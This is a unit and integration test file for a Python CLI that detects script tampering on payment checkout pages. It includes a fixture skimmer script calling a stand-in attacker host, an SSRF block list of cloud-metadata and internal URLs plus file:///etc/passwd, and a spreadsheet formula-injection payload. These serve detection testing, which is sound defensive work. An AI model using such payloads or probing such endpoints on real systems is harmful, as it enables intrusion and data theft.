"""Unit and local HTTP integration tests for the zero-dependency pci643 Python CLI."""

from __future__ import annotations

import contextlib
import http.server
import io
import json
import os
import tempfile
import threading
import unittest

from pci643 import __version__
from pci643.cli import (
    _assert_safe_url,
    _is_blocked_ip,
    build_csv,
    compute_baseline_fingerprints,
    diff_snapshots,
    main,
)


class _FixtureState:
    def __init__(self) -> None:
        self.tampered = False


def _start_server(state: _FixtureState) -> tuple[http.server.ThreadingHTTPServer, str]:
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            if self.path == "/app.js":
                payload = b"console.log('MUTATED');" if state.tampered else b"console.log('CLEAN');"
                self.send_response(200)
                self.send_header("Content-Type", "application/javascript")
                self.end_headers()
                self.wfile.write(payload)
                return
            if self.path == "/skimmer.js":
                self.send_response(200)
                self.send_header("Content-Type", "application/javascript")
                self.end_headers()
                self.wfile.write(b"fetch('https://attacker.invalid');")
                return
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Strict-Transport-Security", "max-age=31536000")
            self.send_header("X-Frame-Options", "DENY")
            self.send_header("X-Content-Type-Options", "nosniff")
            self.send_header("Referrer-Policy", "no-referrer" if not state.tampered else "unsafe-url")
            if not state.tampered:
                self.send_header("Content-Security-Policy", "default-src 'self'; script-src 'self'")
            self.end_headers()
            extra = '<script src="/skimmer.js"></script>' if state.tampered else ""
            body = f"""<!doctype html><html><head>
                <script src="/app.js"></script>
                {extra}
                <script>window.__PAY__ = 1;</script>
                <script type="application/ld+json">{{"@type":"WebPage"}}</script>
            </head><body>Checkout</body></html>""".encode("utf-8")
            self.wfile.write(body)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    host, port = server.server_address
    return server, f"http://{host}:{port}/checkout"


class TestPci643Cli(unittest.TestCase):
    def test_help_and_version(self) -> None:
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            with self.assertRaises(SystemExit) as cm:
                main(["--help"])
        self.assertEqual(cm.exception.code, 0)
        self.assertIn("pci643", buf.getvalue())

        vbuf = io.StringIO()
        with contextlib.redirect_stdout(vbuf):
            with self.assertRaises(SystemExit) as cm:
                main(["--version"])
        self.assertEqual(cm.exception.code, 0)
        self.assertIn(__version__, vbuf.getvalue())

    def test_ssrf_blocks_private_and_metadata_targets(self) -> None:
        blocked_urls = [
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1/admin",
            "http://[::1]/admin",
            "http://[::ffff:127.0.0.1]/admin",
            "http://100.64.0.1/internal",
            "http://10.0.0.1/secret",
            "http://localhost/checkout",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://service.internal/pay",
            "http://127.0.0.1.nip.io/pay",
            "file:///etc/passwd",
            "https://user:pass@example.com/pay",
        ]
        for url in blocked_urls:
            with self.subTest(url=url):
                with self.assertRaises(ValueError):
                    _assert_safe_url(url, allow_localhost=False)

        self.assertTrue(_is_blocked_ip("100.64.1.2"))
        self.assertTrue(_is_blocked_ip("::ffff:169.254.169.254"))
        self.assertFalse(_is_blocked_ip("93.184.216.34"))

        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            code = main(["scan", "--url", "http://169.254.169.254/latest/meta-data/"])
        self.assertEqual(code, 2)
        self.assertIn("Blocked", err.getvalue())

    def test_init_check_diff_and_csv_formula_neutralization(self) -> None:
        state = _FixtureState()
        server, url = _start_server(state)
        try:
            with tempfile.TemporaryDirectory() as tmpdir:
                baseline_path = os.path.join(tmpdir, "nested", ".pci643", "baseline.json")
                csv_path = os.path.join(tmpdir, "nested", ".pci643", "inventory.csv")

                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    code = main(["init", "--url", url, "--out", baseline_path, "--csv", csv_path, "--allow-localhost"])
                self.assertEqual(code, 0)
                self.assertTrue(os.path.isfile(baseline_path))
                self.assertTrue(os.path.isfile(csv_path))

                with open(baseline_path, "r", encoding="utf-8") as fh:
                    snap = json.load(fh)
                self.assertEqual(snap["schemaVersion"], "pci643-baseline/v1")
                self.assertRegex(snap["baselineFingerprint"], r"^sha256:[0-9a-f]{64}$")

                with open(csv_path, "r", encoding="utf-8") as fh:
                    csv_text = fh.read()
                self.assertIn("Business Justification (Req 6.4.3)", csv_text)

                # Clean check -> exit 0
                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    code = main(["check", "--url", url, "--baseline", baseline_path, "--allow-localhost", "--json"])
                self.assertEqual(code, 0)
                self.assertEqual(json.loads(out.getvalue())["verdict"], "PASS")

                # Simulate live tamper -> exit 1
                state.tampered = True
                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    code = main(["check", "--url", url, "--baseline", baseline_path, "--allow-localhost", "--json"])
                self.assertEqual(code, 1)
                diff = json.loads(out.getvalue())
                self.assertEqual(diff["verdict"], "TAMPER_DETECTED")
                codes = {c["code"] for c in diff["changes"]}
                self.assertIn("UNAUTHORIZED_SCRIPT_ADDED", codes)
                self.assertIn("SCRIPT_HASH_MODIFIED", codes)
                self.assertIn("SECURITY_HEADER_REMOVED", codes)
                self.assertIn("SECURITY_HEADER_MODIFIED", codes)

                # Offline diff with --fail-on warn on non-critical header drift
                current_path = os.path.join(tmpdir, "warn-current.json")
                warn_snap = json.loads(json.dumps(snap))
                warn_snap["monitoredHeaders"]["referrer-policy"] = "unsafe-url"
                warn_snap.update(compute_baseline_fingerprints(warn_snap["scripts"], warn_snap["monitoredHeaders"]))
                with open(current_path, "w", encoding="utf-8") as fh:
                    json.dump(warn_snap, fh)

                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    code_high = main(["diff", "--baseline", baseline_path, "--current", current_path, "--fail-on", "high", "--json"])
                self.assertEqual(code_high, 0)

                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    code_warn = main(["diff", "--baseline", baseline_path, "--current", current_path, "--fail-on", "warn", "--json"])
                self.assertEqual(code_warn, 1)
        finally:
            server.shutdown()
            server.server_close()

    def test_csv_neutralizes_formula_injection(self) -> None:
        csv_text = build_csv(
            {
                "capturedAt": "2026-12-30T00:00:00Z",
                "scripts": [
                    {
                        "id": "ext:https://example.com/a.js",
                        "kind": "external",
                        "executionScope": "executable",
                        "category": "unverified-third-party",
                        "vendor": "=CMD|' /C calc'!A0",
                        "src": "https://example.com/a.js",
                        "authorizationStatus": "Pending Review",
                        "businessJustification": "+SUM(A1:A2)",
                        "sriStatus": "missing",
                        "sha384": None,
                        "sha256": None,
                    }
                ],
            }
        )
        self.assertIn("'=CMD|' /C calc'!A0", csv_text)
        self.assertIn("'+SUM(A1:A2)", csv_text)

    def test_diff_snapshots_deterministic_fingerprints(self) -> None:
        scripts = [
            {
                "id": "ext:https://example.com/a.js",
                "kind": "external",
                "executionScope": "executable",
                "src": "https://example.com/a.js",
                "sha256": "sha256-aaa",
                "sha384": "sha384-bbb",
                "declaredIntegrity": "sha384-bbb",
            }
        ]
        headers = {"content-security-policy": "default-src 'self'"}
        fp1 = compute_baseline_fingerprints(scripts, headers)
        fp2 = compute_baseline_fingerprints(list(reversed(scripts)), dict(headers))
        self.assertEqual(fp1, fp2)
        snap = {**fp1, "scripts": scripts, "monitoredHeaders": headers}
        res = diff_snapshots(snap, snap)
        self.assertEqual(res["verdict"], "PASS")
        self.assertEqual(res["exitCode"], 0)
        self.assertTrue(res["fingerprintMatch"])

    def test_sarif_210_output_on_scan_and_tamper_check(self) -> None:
        state = _FixtureState()
        server, url = _start_server(state)
        try:
            with tempfile.TemporaryDirectory() as tmpdir:
                baseline_path = os.path.join(tmpdir, "baseline.json")
                scan_sarif_path = os.path.join(tmpdir, "scan.sarif")
                check_sarif_path = os.path.join(tmpdir, "check.sarif")

                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    code = main(
                        [
                            "init",
                            "--url",
                            url,
                            "--out",
                            baseline_path,
                            "--sarif",
                            scan_sarif_path,
                            "--allow-localhost",
                        ]
                    )
                self.assertEqual(code, 0)
                with open(scan_sarif_path, "r", encoding="utf-8") as fh:
                    scan_sarif = json.load(fh)
                self.assertEqual(scan_sarif["version"], "2.1.0")
                self.assertEqual(scan_sarif["$schema"], "https://json.schemastore.org/sarif-2.1.0.json")

                state.tampered = True
                py_summary_path = os.path.join(tmpdir, "py-step-summary.md")
                old_summary_env = os.environ.get("GITHUB_STEP_SUMMARY")
                os.environ["GITHUB_STEP_SUMMARY"] = py_summary_path
                try:
                    out = io.StringIO()
                    with contextlib.redirect_stdout(out):
                        code = main(
                            [
                                "check",
                                "--url",
                                url,
                                "--baseline",
                                baseline_path,
                                "--sarif",
                                check_sarif_path,
                                "--allow-localhost",
                                "--json",
                            ]
                        )
                finally:
                    if old_summary_env is None:
                        os.environ.pop("GITHUB_STEP_SUMMARY", None)
                    else:
                        os.environ["GITHUB_STEP_SUMMARY"] = old_summary_env
                self.assertEqual(code, 1)
                with open(py_summary_path, "r", encoding="utf-8") as fh:
                    py_summary = fh.read()
                self.assertIn("https://pci643.cuhuuhoang.com/api/badge.svg?url=", py_summary)
                self.assertIn("5-Folder QSA Audit Binder", py_summary)
                with open(check_sarif_path, "r", encoding="utf-8") as fh:
                    sarif = json.load(fh)
                self.assertEqual(sarif["version"], "2.1.0")
                run = sarif["runs"][0]
                self.assertEqual(run["tool"]["driver"]["name"], "PCI643 Guard")
                rule_ids = {r["id"] for r in run["tool"]["driver"]["rules"]}
                found_rules = {r["ruleId"] for r in run["results"]}
                self.assertTrue(found_rules.issubset(rule_ids))
                self.assertIn("PCI-DSS-6.4.3-UNAUTHORIZED-SCRIPT-ADDED", found_rules)
                self.assertIn("PCI-DSS-11.6.1-SCRIPT-HASH-MODIFIED", found_rules)
                self.assertIn("PCI-DSS-11.6.1-SECURITY-HEADER-REMOVED", found_rules)
                for result in run["results"]:
                    self.assertIn(result["level"], ("error", "warning", "note"))
                    self.assertTrue(result["locations"][0]["physicalLocation"]["artifactLocation"]["uri"])
        finally:
            server.shutdown()
            server.server_close()


if __name__ == "__main__":
    unittest.main()
